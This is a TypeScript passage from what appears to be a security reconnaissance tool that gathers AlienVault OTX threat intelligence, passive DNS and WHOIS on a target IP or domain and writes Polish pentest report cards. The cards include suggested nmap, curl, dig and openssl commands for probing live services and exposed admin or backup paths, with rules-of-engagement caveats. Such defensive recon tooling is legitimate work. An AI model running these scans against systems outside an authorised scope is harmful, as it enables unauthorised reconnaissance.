    getJson(`${base}/malware`),
    getJson(`${base}/passive_dns`),
    getJson(`${base}/url_list`),
    getJson(`${base}/http_scans`),
    getJson(`${base}/reputation`),
    getJson(`${base}/geo`),
  ]);
  if (malware && Array.isArray(malware.data) && malware.data.length) {
    facts.otxMalwareCount = malware.data.length;
    rows.push({ k: "Malware samples", v: `${malware.data.length} próbek\n${otxMalwareLines(malware.data, 15).join("\n")}` });
  }
  if (passive && Array.isArray(passive.passive_dns) && passive.passive_dns.length) {
    const ps = otxPassiveSummary(passive.passive_dns);
    facts.otxPassiveCount = passive.passive_dns.length;
    rows.push({ k: "Passive DNS — podsumowanie", v: `${ps.total} wpisów · ${ps.hosts} hostów · ${ps.addresses} adresów IP\nTypy rekordów: ${Object.entries(ps.types).sort((a, b) => b[1] - a[1]).map(([t, n]) => `${t}: ${n}`).join(" · ") || "—"}${ps.first || ps.last ? `\nZakres czasu: ${ps.first?.slice(0, 10) || "?"} → ${ps.last?.slice(0, 10) || "?"}` : ""}\nNajczęstsze hosty: ${ps.topHosts.join(", ") || "—"}\nNajczęstsze IP: ${ps.topIps.join(", ") || "—"}` });
    rows.push(...otxPassiveRows(passive.passive_dns, 25));
    const hostnames = uniq(passive.passive_dns.map((e: any) => asStr(e.hostname)).filter(Boolean) as string[]);
    if (hostnames.length) facts.hostnames = uniq([...(facts.hostnames || []), ...hostnames]);
    {
      const base = facts.baseDomain || (facts.hostname ? baseDomainOf(facts.hostname) : "");
      const knownSubs = new Set([...(facts.discoveredSubdomains || []), ...(facts.commonSubdomains || []).map(h => h.name), ...(facts.hostname ? [facts.hostname] : [])].map(n => n.toLowerCase()));
      const outside = hostnames.filter(h => {
        const low = h.toLowerCase().replace(/\.$/, "");
        return (!base || (low !== base && !low.endsWith(`.${base}`))) && !knownSubs.has(low);
      });
      const related = hostnames.filter(h => base && (h.toLowerCase() === base || h.toLowerCase().endsWith(`.${base}`)));
      const corr: string[] = [];
      if (related.length) corr.push(`Hosty w domenie celu (${related.length}): ${related.slice(0, 25).join(", ")}${related.length > 25 ? " …" : ""} — porównaj z listą subdomen z CT/DNS brute; brakujące nazwy dodaj do zakresu testów (jeśli RoE obejmuje subdomeny).`);
      if (outside.length) corr.push(`Hosty poza domeną celu / nierozpoznane (${outside.length}): ${outside.slice(0, 30).join(", ")}${outside.length > 30 ? " …" : ""} — mogą wskazywać współdzielony hosting, parkowanie domen, stary właściciel IP lub inne usługi na tym adresie; NIE testuj ich bez rozszerzenia zakresu.`);
      if (facts.hostname && !hostnames.includes(facts.hostname)) corr.push(`Bieżący host ${facts.hostname} nie występuje w historycznym passive DNS — możliwa migracja/usunięcie rekordu; potwierdź dig +short A ${facts.hostname}.`);
      if (corr.length) rows.push({ k: "🔗 Korelacja wskaźników — passive DNS vs domena celu", v: corr.join("\n") });
    }
  } else {
    rows.push({ k: "Passive DNS (OTX)", v: "Brak danych passive DNS w odpowiedzi (endpoint może wymagać klucza API lub nie mieć historii)." });
  }
  if (urls && Array.isArray(urls.url_list) && urls.url_list.length) {
    const ui = otxUrlInsights(urls.url_list);
    facts.otxUrlCount = urls.url_list.length;
    rows.push({ k: "URL-e — podsumowanie", v: `${ui.total} URL-i · ${ui.hosts.length} hostów\nSchematy: ${Object.entries(ui.schemes).map(([k, n]) => `${k}: ${n}`).join(" · ") || "—"} · kody HTTP: ${Object.entries(ui.statuses).sort((a, b) => b[1] - a[1]).map(([k, n]) => `${k}: ${n}`).join(" · ") || "—"}${ui.earliest || ui.latest ? `\nZakres czasu: ${ui.earliest?.slice(0, 10) || "?"} → ${ui.latest?.slice(0, 10) || "?"}` : ""}${Object.keys(ui.extensions).length ? `\nRozszerzenia: ${Object.entries(ui.extensions).sort((a, b) => b[1] - a[1]).slice(0, 10).map(([k, n]) => `.${k}: ${n}`).join(" · ")}` : ""}\nHosty: ${ui.hosts.slice(0, 20).join(", ") || "—"}` });
    if (ui.suspicious.length) rows.push({ k: "⚠️ URL-e wymagające uwagi", v: ui.suspicious.join("\n") });
    rows.push(...otxUrlRows(urls.url_list, 15));
  }
  const httpEntries = parseOtxHttpScans(httpScans);
  if (httpEntries.length) {
    rows.push(...otxHttpRows(httpEntries, 15));
    applyOtxHttpIntel(httpEntries, facts);
  } else {
    rows.push({ k: "Historia HTTP (OTX)", v: "Brak historycznych skanów HTTP dla tego IP w publicznym OTX." });
  }
  const geoData = geo?.data || geo;
  if (geoData && (geoData.country_code || geoData.asn)) {
    voteCountry(facts, geoData.country_code, geoData.country_name);
    if (geoData.city) voteCity(facts, geoData.city);
    rows.push({ k: "Geo / ASN (OTX)", v: [geoData.city, geoData.country_name || geoData.country_code, geoData.asn].filter(Boolean).join(" · ") });
  }
  const repValue = reputation?.reputation;
  if (repValue !== undefined && repValue !== null) {
    rows.push({ k: "Reputacja — wartość liczbowa", v: `${repValue} · historyczny wskaźnik OTX (nie jest werdyktem)` });
  }
  const whoisRows = parseOtxWhois((d as any).whois);
  if (whoisRows.length) rows.push({ k: "WHOIS (OTX)", v: whoisRows.map(r => `${r.k}: ${r.v}`).join("\n") });
  const advice: string[] = [];
  if (count >= 10 || malwareFamilies.length || adversaries.length || summary.tags.some(t => /c2|botnet|malware|ransom|phish|scanner|brute/i.test(t))) advice.push("Silne sygnały wywiadu zagrożeń (threat intel) — potraktuj host jako podejrzany: sprawdź logi połączeń i reputację w innych źródłach oraz ogranicz zaufanie do ruchu przychodzącego i wychodzącego z tego IP.");
  if (malwareFamilies.length) advice.push(`Rodziny malware wskazane w pulsach: ${malwareFamilies.slice(0, 8).join(", ")} — skoreluj z EDR/AV i ruchem sieciowym.`);
  if (httpEntries.some(e => (e.bodyHints || []).length)) advice.push("Historyczne skany HTTP ujawniły ciekawe endpointy/błędy (phpinfo, panele, listingi) — sprawdź, czy nadal są wystawione, i zabezpiecz je.");
  if (passive && Array.isArray(passive.passive_dns) && passive.passive_dns.length) advice.push("Passive DNS pokazuje historyczne powiązania hostów z tym IP — zweryfikuj, czy wszystkie nadal należą do celu i czy nie ma porzuconych usług.");
  if (!advice.length) advice.push("Brak wyraźnych sygnałów zagrożenia w OTX. Pamiętaj, że brak pulse’ów nie oznacza bezpieczeństwa — zweryfikuj porty i usługi własnym skanem.");
  rows.push({ k: "Wnioski / działania", v: advice.join("\n") });
  {
    const hostRef = facts.hostname || ip;
    const steps: string[] = [
      `1. Potwierdź bieżącą własność IP: dig +short -x ${ip} · whois ${ip} · curl -sk https://stat.ripe.net/data/prefix-overview/data.json?resource=${encodeURIComponent(ip)} — porównaj ASN/organizację z kartą RIPEstat.`,
      `2. Zweryfikuj żywe usługi na IP: nmap -sV -Pn -p ${(facts.openPorts || []).slice(0, 30).join(",") || "80,443"} ${ip} (tylko w RoE; najpierw banner) i porównaj z historycznymi portami HTTP z OTX (${facts.otxHttpCount || 0}).`,
    ];
    if (facts.otxHttp?.length) steps.push(`3. Historia HTTP OTX wskazuje ${facts.otxHttp.length} skanów — sprawdź, czy wskazane porty/ścieżki (phpinfo, panele, listingi) nadal odpowiadają: curl -skI http://${ip}:<port>/; jeśli nie — odnotuj jako zmianę infrastruktury.`);
    else steps.push("3. Brak historii HTTP w OTX — oprzyj się na własnym bannerze (nmap -sV/curl) i certyfikacie TLS.");
    if (facts.otxPassiveCount) steps.push(`4. Passive DNS (${facts.otxPassiveCount} wpisów): dla hostów powiązanych z IP sprawdź, czy nadal rozwiązują się na ten adres (dig +short A <host>) i czy należą do zakresu; porzucone wpisy to trop do takeover/historycznych usług.`);
    if (malwareFamilies.length || (facts.otxPulses || 0) > 0) steps.push(`5. Threat intel: skoreluj rodziny malware (${malwareFamilies.slice(0, 5).join(", ") || "—"}) i IOC z pulsów z logami DNS/proxy/EDR; sprawdź, czy host łączy się z C2 lub czy inne hosty w sieci łączą się z tym IP.`);
    steps.push(`6. Reputacja: sprawdź AbuseIPDB/VirusTotal/Shodan (linki niżej) i porównaj daty — stary pulse nie oznacza aktywnego zagrożenia, a współdzielony hosting może generować false positive.`);
    steps.push("7. Udokumentuj: źródło (OTX), datę pulsu, IOC, wynik weryfikacji na żywo i różnicę historyczny vs bieżący — to format wniosku w raporcie.");
    rows.push({ k: "🎯 Następne kroki pentestera (OTX → weryfikacja na żywo → dowód)", v: steps.join("\n") });
  }
  rows.push({ k: "Linki", v: [linkHtml(`https://otx.alienvault.com/indicator/ip/${encodeURIComponent(ip)}`, "OTX — pełny raport IP"), linkHtml(`https://otx.alienvault.com/browse/pulses/?q=${encodeURIComponent(ip)}`, "OTX — pulsy z tym IP"), linkHtml(`https://www.virustotal.com/gui/ip-address/${encodeURIComponent(ip)}`, "VirusTotal"), linkHtml(`https://www.abuseipdb.com/check/${encodeURIComponent(ip)}`, "AbuseIPDB")].join(" · "), html: true });
  rows.push({ k: "Interpretacja", v: "Pulse to publiczna kolekcja IOC utworzona przez społeczność. Liczba pulse’ów i ich treść są sygnałami do weryfikacji; nie dowodzą, że host jest obecnie przejęty. Passive DNS, URL-e i historia HTTP pokazują historyczne obserwacje OTX, a nie bieżący stan usług. Endpointy passive_dns/url_list często wymagają klucza API — skaner pomija je, jeśli zwrócą 403." });
  out.push({ title: "🛡️ AlienVault OTX — reputacja IP", rows });
}
async function addOtxDomainIntel(hostname: string, facts: Facts, out: Card[]): Promise<void> {
  const base = `https://otx.alienvault.com/api/v1/indicators/domain/${encodeURIComponent(hostname)}`;
  const d = await getJson(`${base}/general`);
  if (!d) return;
  const pi = d.pulse_info || {};
  const pulses: any[] = Array.isArray(pi.pulses) ? pi.pulses : [];
  const count = typeof pi.count === "number" ? pi.count : pulses.length;
  facts.otxPulses = Math.max(facts.otxPulses || 0, count);
  const summary = otxPulseSummary(pulses, 10);
  const related = pi.related?.other || {};
  const tags = uniq([...summary.tags, ...(related.tags || []).map(String), ...((related.malware_families || []).map(String) as string[])]);
  const agg = otxPulseAggregates(summary.meta);
  const countries = uniq([...agg.countries, ...((related.targeted_countries || []).map(String) as string[]), ...((related.countries || []).map(String) as string[])]);
  const industries = uniq([...agg.industries, ...((related.industries || []).map(String) as string[])]);
  const authors = uniq([...agg.authors, ...((related.authors || []).map(String) as string[])]);
  const malFamilies = uniq([...summary.malware, ...((related.malware_families || []).map(String) as string[])]);
  const adversaries = uniq([...summary.adversaries, ...((related.adversary || []).map(String) as string[])]);
  facts.otxTags = uniq([...(facts.otxTags || []), ...tags]).slice(0, 40);
  facts.otxPulseDetails = [...(facts.otxPulseDetails || []), ...summary.meta];
  facts.otxMalware = uniq([...(facts.otxMalware || []), ...malFamilies]);
  facts.otxAdversaries = uniq([...(facts.otxAdversaries || []), ...adversaries]);
  facts.otxAuthors = uniq([...(facts.otxAuthors || []), ...authors]);
  facts.otxCountries = uniq([...(facts.otxCountries || []), ...countries]);
  facts.otxIndustries = uniq([...(facts.otxIndustries || []), ...industries]);
  facts.otxPulses = Math.max(facts.otxPulses || 0, count);
  const mergedTypes: Record<string, number> = { ...(facts.otxTypeCounts || {}) };
  for (const [type, n] of Object.entries(summary.typeCounts)) mergedTypes[type] = (mergedTypes[type] || 0) + n;
  facts.otxTypeCounts = mergedTypes;
  if (summary.firstSeen || summary.lastSeen) {
    const range = [summary.firstSeen && `od ${summary.firstSeen.slice(0, 10)}`, summary.lastSeen && `do ${summary.lastSeen.slice(0, 10)}`].filter(Boolean).join(" ");
    facts.otxPulseRange = [facts.otxPulseRange, range].filter(Boolean).join(" · ");
  }
  const whoisRows = parseOtxWhois((d as any).whois);
  const validationRaw: any[] = Array.isArray(d.validation) ? d.validation : [];
  const validation = validationRaw.map((v: any) => {
    const msg = asStr(v?.message) || asStr(v?.name) || (typeof v === "string" ? v : "");
    const src = asStr(v?.source);
    return msg ? `${src ? `[${src}] ` : ""}${msg}` : "";
  }).filter(Boolean);
  const alexaRaw = asStr((d as any).alexa);
  const alexaRank = asNum((d as any).alexa) ?? (alexaRaw && !/^https?:/i.test(alexaRaw) ? asNum(/(\d{1,3}(?:[.,]\d{3})*|\d+)/.exec(alexaRaw)?.[1]?.replace(/[.,]/g, "")) : undefined);
  const rankMatch = validation.map((v: any) => /(alexa|akamai)\s*(?:popular domain)?[^#\d]*#?\s*([\d,]+)/i.exec(String(v))).find(Boolean);
  const popularityBits: string[] = [];
  if (alexaRank) popularityBits.push(`Alexa rank: #${alexaRank.toLocaleString("pl-PL")}`);
  else if (rankMatch) popularityBits.push(`${rankMatch[1][0].toUpperCase()}${rankMatch[1].slice(1).toLowerCase()} rank: #${Number(rankMatch[2].replace(/,/g, "")).toLocaleString("pl-PL")}`);
  if (alexaRaw && !alexaRank && !/^https?:/i.test(alexaRaw)) popularityBits.push(`Alexa: ${alexaRaw}`);
  const falsePositive: string[] = uniq([
    ...((Array.isArray((d as any).false_positive) ? (d as any).false_positive : []) as any[])
      .map((fp: any) => asStr(fp?.assessment) || asStr(fp?.value))
      .filter((s: string | undefined): s is string => !!s),
    ...validationRaw.filter((v: any) => /false[_-]?positive/i.test(asStr(v?.source) || "")).map((v: any) => asStr(v?.message) || asStr(v?.name) || "").filter(Boolean),
  ]);
  const rows: Row[] = [
    { k: "Domena sprawdzona", v: hostname },
    { k: "Reputacja OTX", v: typeof d.reputation === "number" ? `${d.reputation} · ocena społeczności OTX, nie werdykt` : "brak wyniku" },
    { k: "Powiązane pulsy", v: `${count} · liczba kolekcji OTX, które wymieniają domenę` },
    { k: "Tagi", v: tags.slice(0, 40).join(", ") || "—" },
    { k: "Malware (pulsy)", v: malFamilies.join(", ") || "—" },
    { k: "Adwersarze (pulsy)", v: adversaries.join(", ") || "—" },
    { k: "Branże", v: industries.join(", ") || "—" },
    { k: "Kraje docelowe (pulsy)", v: countries.join(", ") || "—" },
    { k: "Autorzy pulsów", v: authors.slice(0, 25).join(", ") || "—" },
    { k: "TLP w pulsach", v: agg.tlps.join(", ") || "—" },
    { k: "Pulsy (najnowsze)", v: summary.lines.join("\n") || "Brak pulse’ów w zwróconym zestawie." },
  ];
  const typeEntries = Object.entries(summary.typeCounts).sort((a, b) => b[1] - a[1]);
  if (typeEntries.length) rows.push({ k: "IOC — typy w pulsach", v: typeEntries.map(([type, n]) => `${type}: ${n.toLocaleString("pl-PL")}`).join(" · ") });
  if (summary.firstSeen || summary.lastSeen) {
    const span: string[] = [];
    if (summary.firstSeen) span.push(`najstarszy pulse: ${summary.firstSeen.slice(0, 10)}`);
    if (summary.lastSeen) span.push(`ostatnia aktualizacja: ${summary.lastSeen.slice(0, 10)}`);
    rows.push({ k: "Pulsy — zakres czasu", v: span.join(" · ") });
  }
  const pulseLinksDomain = otxPulseLinks(summary.meta);
  if (pulseLinksDomain) rows.push(pulseLinksDomain);
  if (summary.attackIds.length) {
    rows.push({ k: "MITRE ATT&CK (pulsy)", v: summary.attackIds.slice(0, 30).join(" · ") + "\nTaktyki/techniki zgłoszone przez autorów pulsów — kontekst, nie potwierdzenie wykorzystania wobec domeny." });
    rows.push({ k: "MITRE ATT&CK — co oznaczają techniki z pulsów (opis + test)", v: attackGlossaryLines(summary.attackIds).join("\n") });
  }
  if (summary.meta.length) {
    const activity = otxPulseActivity(summary.meta);
    if (activity) rows.push({ k: "Aktywność pulsów (miesiąc utworzenia)", v: `${activity}\nLiczba najnowszych pulsów wg miesiąca — pozwala ocenić, czy sygnały są świeże.` });
    const topAuthors = otxCountList(summary.meta.map(p => p.author).filter(Boolean) as string[]);
    if (topAuthors) rows.push({ k: "Najaktywniejsi autorzy pulsów", v: topAuthors });
    const topMalware = otxCountList(summary.meta.flatMap(p => p.malware));
    if (topMalware) rows.push({ k: "Malware — częstość w pulsach", v: topMalware });
    const topAttack = otxCountList(summary.meta.flatMap(p => p.attackIds || []));
    if (topAttack) rows.push({ k: "ATT&CK — częstość w pulsach", v: topAttack });
  }
  const refsRawDomain: unknown[] = Array.isArray((pi as any).references) ? (pi as any).references : [];
  if (refsRawDomain.length) {
    const refInfo = otxReferenceSummary(refsRawDomain);
    const refLines = [
      `${refsRawDomain.length} referencji w pulsach · ${refInfo.hosts.length} różnych hostów`,
      refInfo.hosts.length ? `Hosty: ${refInfo.hosts.join(" · ")}` : "",
      refInfo.urls.length ? `Przykłady:\n${refInfo.urls.slice(0, 12).map(url => linkHtml(url, url.length > 110 ? `${url.slice(0, 107)}…` : url)).join("\n")}` : "",
    ].filter(Boolean).join("\n");
    rows.push({ k: "Referencje pulsów (źródła)", v: refLines, html: refInfo.urls.length > 0 });
    facts.otxRelated = [
      ...(facts.otxRelated || []),
      ...(refInfo.hosts.length ? [{ label: "referencje — hosty", count: refInfo.hosts.length, sample: refInfo.hosts.slice(0, 8) }] : []),
      ...(summary.attackIds.length ? [{ label: "MITRE ATT&CK", count: summary.attackIds.length, sample: summary.attackIds.slice(0, 8) }] : []),
    ];
  } else if (summary.attackIds.length) {
    facts.otxRelated = [...(facts.otxRelated || []), { label: "MITRE ATT&CK", count: summary.attackIds.length, sample: summary.attackIds.slice(0, 8) }];
  }
  if (popularityBits.length) {
    const popularity = popularityBits.join(" · ");
    facts.otxPopularity = popularity;
    rows.push({ k: "Popularność (OTX)", v: `${popularity} · im wyższy rank, tym mniej popularna domena; popularne domeny są częściej celem phishingu` });
  }
  if (whoisRows.length) {
    if (!facts.domainRegistrar) facts.domainRegistrar = whoisRows.find(r => r.k === "Rejestrator")?.v;
    if (!facts.domainCreated) facts.domainCreated = whoisRows.find(r => r.k === "Utworzona")?.v;
    if (!facts.domainExpires) facts.domainExpires = whoisRows.find(r => r.k === "Wygasa")?.v;
    if (!facts.nameservers?.length) {
      const ns = whoisRows.find(r => r.k === "Nameserver")?.v;
      if (ns) facts.nameservers = ns.split(/\s*,\s*/).filter(Boolean);
    }
    rows.push({ k: "WHOIS (OTX)", v: whoisRows.map(r => `${r.k}: ${r.v}`).join("\n") });
  }
  if (validation.length) rows.push({ k: "Walidacja OTX", v: validation.join(" · ") });
  if (falsePositive.length) {
    facts.otxFalsePositive = falsePositive;
    rows.push({ k: "Fałszywe trafienia (OTX)", v: `⚠️ OTX oznaczył część obserwacji jako false positive: ${falsePositive.join(" · ")}. Nie traktuj pulse’ów bezkrytycznie — sprawdź kontekst.` });
  }
  const [passive, urls, malware, httpScans] = await Promise.all([
    getJson(`${base}/passive_dns`),
    getJson(`${base}/url_list`),
    getJson(`${base}/malware`),
    getJson(`${base}/http_scans`),
  ]);
  const httpEntries = parseOtxHttpScans(httpScans);
  if (passive && Array.isArray(passive.passive_dns) && passive.passive_dns.length) {
    const ps = otxPassiveSummary(passive.passive_dns, hostname);
    facts.otxPassiveCount = passive.passive_dns.length;
    rows.push({ k: "Passive DNS — podsumowanie", v: `${ps.total} wpisów · ${ps.hosts} hostów · ${ps.addresses} adresów IP\nTypy rekordów: ${Object.entries(ps.types).sort((a, b) => b[1] - a[1]).map(([t, n]) => `${t}: ${n}`).join(" · ") || "—"}${ps.first || ps.last ? `\nZakres czasu: ${ps.first?.slice(0, 10) || "?"} → ${ps.last?.slice(0, 10) || "?"}` : ""}\nHosty w domenie: ${ps.relatedHosts.slice(0, 30).join(", ") || "—"}\nNajczęstsze IP: ${ps.topIps.join(", ") || "—"}` });
    rows.push(...otxPassiveRows(passive.passive_dns, 25));
    const names: string[] = uniq<string>((passive.passive_dns as any[])
      .map((e: any) => asStr(e.hostname))
      .filter((h: string | undefined): h is string => !!h && (h === hostname || h.endsWith(`.${hostname}`))));
    if (names.length) {
      facts.discoveredSubdomains = pushUnique(facts.discoveredSubdomains, names);
      facts.subdomainCount = Math.max(facts.subdomainCount || 0, names.length);
    }
    const ipHosts = new Map<string, Set<string>>();
    for (const entry of passive.passive_dns as any[]) {
      const addr = asStr(entry.address)?.trim();
      const host = asStr(entry.hostname)?.toLowerCase().replace(/\.$/, "");
      if (!addr || !host) continue;
      if (!ipHosts.has(addr)) ipHosts.set(addr, new Set());
      ipHosts.get(addr)!.add(host);
    }
    const shared = Array.from(ipHosts.entries()).filter(([, hosts]) => hosts.size > 1).sort((a, b) => b[1].size - a[1].size).slice(0, 10);
    if (shared.length) {
      const base = facts.baseDomain || baseDomainOf(hostname);
      const outside = uniq(shared.flatMap(([, hosts]) => Array.from(hosts).filter(h => h !== base && !h.endsWith(`.${base}`))));
      rows.push({ k: "Wspólna infrastruktura (passive DNS)", v: `${shared.map(([addr, hosts]) => `${addr} ← ${Array.from(hosts).slice(0, 8).join(", ")}${hosts.size > 8 ? ` … (+${hosts.size - 8})` : ""}`).join("\n")}${outside.length ? `\nHosty poza domeną celu (mogą wskazywać wspólny hosting/CDN): ${outside.slice(0, 20).join(", ")}` : ""}\nWspólny adres IP nie dowodzi powiązania właścicielskiego — może to być hosting, CDN lub parkowanie domen.` });
    }
    {
      const base = facts.baseDomain || baseDomainOf(hostname);
      const allHosts = uniq<string>((passive.passive_dns as any[]).map((e: any) => asStr(e.hostname)).filter(Boolean) as string[]).map(h => h.toLowerCase().replace(/\.$/, ""));
      const allIps = uniq<string>((passive.passive_dns as any[]).map((e: any) => asStr(e.address)).filter(Boolean) as string[]);
      const inScope = allHosts.filter(h => h === base || h.endsWith(`.${base}`));
      const outScope = allHosts.filter(h => !(h === base || h.endsWith(`.${base}`)));
      const known = new Set([...(facts.discoveredSubdomains || []), ...(facts.commonSubdomains || []).map(h => h.name)].map(n => n.toLowerCase()));
      const notYetKnown = inScope.filter(h => !known.has(h));
      const corr: string[] = [];
      corr.push(`Hosty w domenie (${inScope.length}): ${inScope.slice(0, 25).join(", ") || "—"}${inScope.length > 25 ? " …" : ""}`);
      if (notYetKnown.length) corr.push(`Nowe nazwy w domenie, których nie było w CT/DNS brute (${notYetKnown.length}): ${notYetKnown.slice(0, 20).join(", ")} — dodaj do zakresu testów, jeśli RoE obejmuje subdomeny; sprawdź, czy nie są porzucone (dig +short CNAME <host>).`);
      if (outScope.length) corr.push(`Hosty poza domeną (${outScope.length}): ${outScope.slice(0, 25).join(", ")}${outScope.length > 25 ? " …" : ""} — mogą należeć do CDN/hostingu lub byłych właścicieli; nie testuj bez rozszerzenia zakresu.`);
      const currentIps = uniq([facts.ip || "", ...(facts.commonSubdomains || []).flatMap(h => h.ips)].filter(Boolean));
      const historicalOnlyIps = allIps.filter(ip => !currentIps.includes(ip));
      if (historicalOnlyIps.length) corr.push(`Historyczne IP spoza bieżącego rozpoznania (${historicalOnlyIps.length}): ${historicalOnlyIps.slice(0, 15).join(", ")} — sprawdź w RIPEstat/Shodan, czy stare IP nie należy teraz do innego podmiotu (ryzyko przejęcia/reputacji) i czy nie ma na nim starych usług.`);
      if (httpEntries.length) {
        const httpHosts = uniq(httpEntries.flatMap(e => [...(e.port ? [`port ${e.port}`] : []), ...(e.aDomains || []), ...(e.certNames || [])]));
        corr.push(`Historia HTTP OTX (${httpEntries.length} skanów) — porty/hosty/SAN do porównania z bieżącym stanem: ${httpHosts.slice(0, 30).join(", ") || "—"}`);
      }
      if (facts.otxFalsePositive?.length) corr.push(`⚠️ OTX oznaczył część obserwacji jako false positive: ${facts.otxFalsePositive.slice(0, 6).join(" · ")} — weryfikuj kontekst przed uznaniem domeny za złośliwą.`);
      rows.push({ k: "🔗 Korelacja wskaźników — passive DNS / historyczne IP / HTTP vs bieżący stan", v: corr.join("\n") });
    }
  } else {
    rows.push({ k: "Passive DNS (OTX)", v: "Brak danych passive DNS w odpowiedzi (endpoint może wymagać klucza API lub nie mieć historii)." });
  }
  if (urls && Array.isArray(urls.url_list) && urls.url_list.length) {
    const ui = otxUrlInsights(urls.url_list);
    facts.otxUrlCount = urls.url_list.length;
    rows.push({ k: "URL-e — podsumowanie", v: `${ui.total} URL-i · ${ui.hosts.length} hostów\nSchematy: ${Object.entries(ui.schemes).map(([k, n]) => `${k}: ${n}`).join(" · ") || "—"} · kody HTTP: ${Object.entries(ui.statuses).sort((a, b) => b[1] - a[1]).map(([k, n]) => `${k}: ${n}`).join(" · ") || "—"}${ui.earliest || ui.latest ? `\nZakres czasu: ${ui.earliest?.slice(0, 10) || "?"} → ${ui.latest?.slice(0, 10) || "?"}` : ""}${Object.keys(ui.extensions).length ? `\nRozszerzenia: ${Object.entries(ui.extensions).sort((a, b) => b[1] - a[1]).slice(0, 10).map(([k, n]) => `.${k}: ${n}`).join(" · ")}` : ""}\nHosty: ${ui.hosts.slice(0, 20).join(", ") || "—"}` });
    if (ui.suspicious.length) rows.push({ k: "⚠️ URL-e wymagające uwagi", v: ui.suspicious.join("\n") });
    rows.push(...otxUrlRows(urls.url_list, 15));
  }
  if (httpEntries.length) {
    rows.push(...otxHttpRows(httpEntries, 12));
    applyOtxHttpIntel(httpEntries, facts);
    const hosts = uniq(httpEntries.flatMap(e => [...(e.aDomains || []), ...(e.certNames || [])]));
    if (hosts.length) facts.discoveredSubdomains = pushUnique(facts.discoveredSubdomains, hosts.filter(h => h === hostname || h.endsWith(`.${hostname}`)));
  } else {
    rows.push({ k: "Historia HTTP (OTX)", v: "Brak historycznych skanów HTTP dla tej domeny w publicznym OTX." });
  }
  if (malware && Array.isArray(malware.data) && malware.data.length) {
    facts.otxMalwareCount = Math.max(facts.otxMalwareCount || 0, malware.data.length);
    rows.push({ k: "Malware samples", v: `${malware.data.length} próbek\n${otxMalwareLines(malware.data, 12).join("\n")}` });
  } else {
    rows.push({ k: "Malware samples", v: "Brak powiązanych próbek malware w odpowiedzi OTX." });
  }
  const adviceDomain: string[] = [];
  const tagsLower = tags.map(t => t.toLowerCase());
  if (count >= 10 || malFamilies.length || adversaries.length || tagsLower.some(t => /phish|malware|ransom|botnet|c2|phishing|scam|fraud/.test(t))) adviceDomain.push("Domena ma sygnały threat intel (pulsy/malware/adwersarze) — sprawdź, czy witryna nie została przejęta lub nie służy do phishingu/malware, i przejrzyj historię DNS/HTTP.");
  if (falsePositive.length) adviceDomain.push("OTX oznaczył część obserwacji jako false positive — zweryfikuj kontekst, zanim uznasz domenę za złośliwą.");
  if (httpEntries.length) adviceDomain.push("Historia HTTP OTX zawiera historyczne nagłówki/tytuły/certyfikaty — porównaj je z bieżącą konfiguracją (mogą ujawniać stare panele, hosty lub wygasłe usługi).");
  if (rows.some(r => r.k.includes("URL-e wymagające uwagi"))) adviceDomain.push("Wśród historycznych URL-i są ścieżki/pliki wymagające uwagi (login, admin, archiwa, binaria) — sprawdź, czy nadal działają i czy nie są porzucone.");
  if (!adviceDomain.length) adviceDomain.push("Brak wyraźnych sygnałów zagrożenia w OTX. Brak pulse’ów nie jest gwarancją bezpieczeństwa — oceń nagłówki, subdomeny i certyfikaty.");
  rows.push({ k: "Wnioski / działania", v: adviceDomain.join("\n") });
  {
    const base = facts.baseDomain || baseDomainOf(hostname);
    const steps: string[] = [
      `1. Potwierdź DNS i własność: dig +short A ${hostname} · dig +short AAAA ${hostname} · dig +short NS ${base} · whois ${base} — porównaj z historycznymi IP z passive DNS.`,
      `2. Sprawdź żywą stronę i przekierowania: curl -skIL https://${hostname}/ | head -n 20 · curl -sk https://${hostname}/ | grep -io '<title>[^<]*' — porównaj tytuł/nagłówki z historią HTTP OTX (${httpEntries.length} skanów).`,
      `3. Zweryfikuj certyfikat TLS (SAN ujawnia inne hosty): openssl s_client -connect ${hostname}:443 -servername ${hostname} </dev/null 2>/dev/null | openssl x509 -noout -subject -issuer -dates -ext subjectAltName.`,
      `4. Przejrzyj passive DNS (${facts.otxPassiveCount || 0} wpisów) pod kątem hostów w domenie spoza CT/DNS brute oraz historycznych IP; dla każdego nowego hosta: dig +short CNAME <host> i sprawdź, czy nie jest dangling.`,
      `5. Jeśli w pulsach są malware/adwersarze (${malFamilies.length}/${adversaries.length}): skoreluj IOC z logami DNS/proxy/EDR i sprawdź, czy domena nie została przejęta lub nie hostuje phishingu (formularze logowania, przekierowania, świeże poddomeny).`,
      `6. Sprawdź URL-e z OTX wymagające uwagi (${facts.otxUrlCount || 0} URL-i) — czy ścieżki admin/login/backup nadal odpowiadają; tylko odczyt w RoE, bez pobierania danych.`,
      "7. Udokumentuj: źródło i datę pulsu, obserwowane IOC, wynik weryfikacji na żywo oraz różnicę historyczny vs bieżący.",
    ];
    if (falsePositive.length) steps.splice(1, 0, `⚠️ Uwaga poza numeracją kroków — OTX false positive: ${falsePositive.slice(0, 4).join(" · ")} — najpierw wyjaśnij, które obserwacje są błędne, zanim oprzesz raport na pulsach.`);
    rows.push({ k: "🎯 Następne kroki pentestera (OTX → weryfikacja na żywo → dowód)", v: steps.join("\n") });
  }
  rows.push({ k: "Linki", v: [linkHtml(`https://otx.alienvault.com/indicator/domain/${encodeURIComponent(hostname)}`, "OTX — pełny raport domeny"), linkHtml(`https://otx.alienvault.com/browse/pulses/?q=${encodeURIComponent(hostname)}`, "OTX — pulsy z domeną"), linkHtml(`https://www.virustotal.com/gui/domain/${encodeURIComponent(hostname)}`, "VirusTotal"), linkHtml(`https://urlscan.io/domain/${encodeURIComponent(hostname)}`, "URLScan")].join(" · "), html: true });
  rows.push({ k: "Interpretacja", v: "Pulse to publiczna kolekcja IOC utworzona przez społeczność. Wpis może dotyczyć tylko konkretnego URL-a lub historycznej aktywności, a nie całej domeny obecnie. Dane WHOIS/passive DNS z OTX mają charakter historyczny." });
  out.push({ title: "🛡️ AlienVault OTX — domena", rows });
}
async function addIpapiIsIntel(ip: string, facts: Facts, out: Card[]): Promise<void> {
  const d = await getJson(`https://api.ipapi.is/?q=${encodeURIComponent(ip)}`);
  if (!d) return;
  if (d.asn) voteAsn(facts, String(d.asn).split(" ")[0]);
  voteCountry(facts, d.country_code || d.country, d.country);
  voteCity(facts, d.city);
  if (d.timezone) setIfEmpty(facts, "timezone", String(d.timezone));
  if (d.hostname) setIfEmpty(facts, "ptr", String(d.hostname));
  if (d.is_bogon) addRisk(facts, "Bogon");
  out.push({ title: "🛡️ ipapi.is — host / firma", rows: [
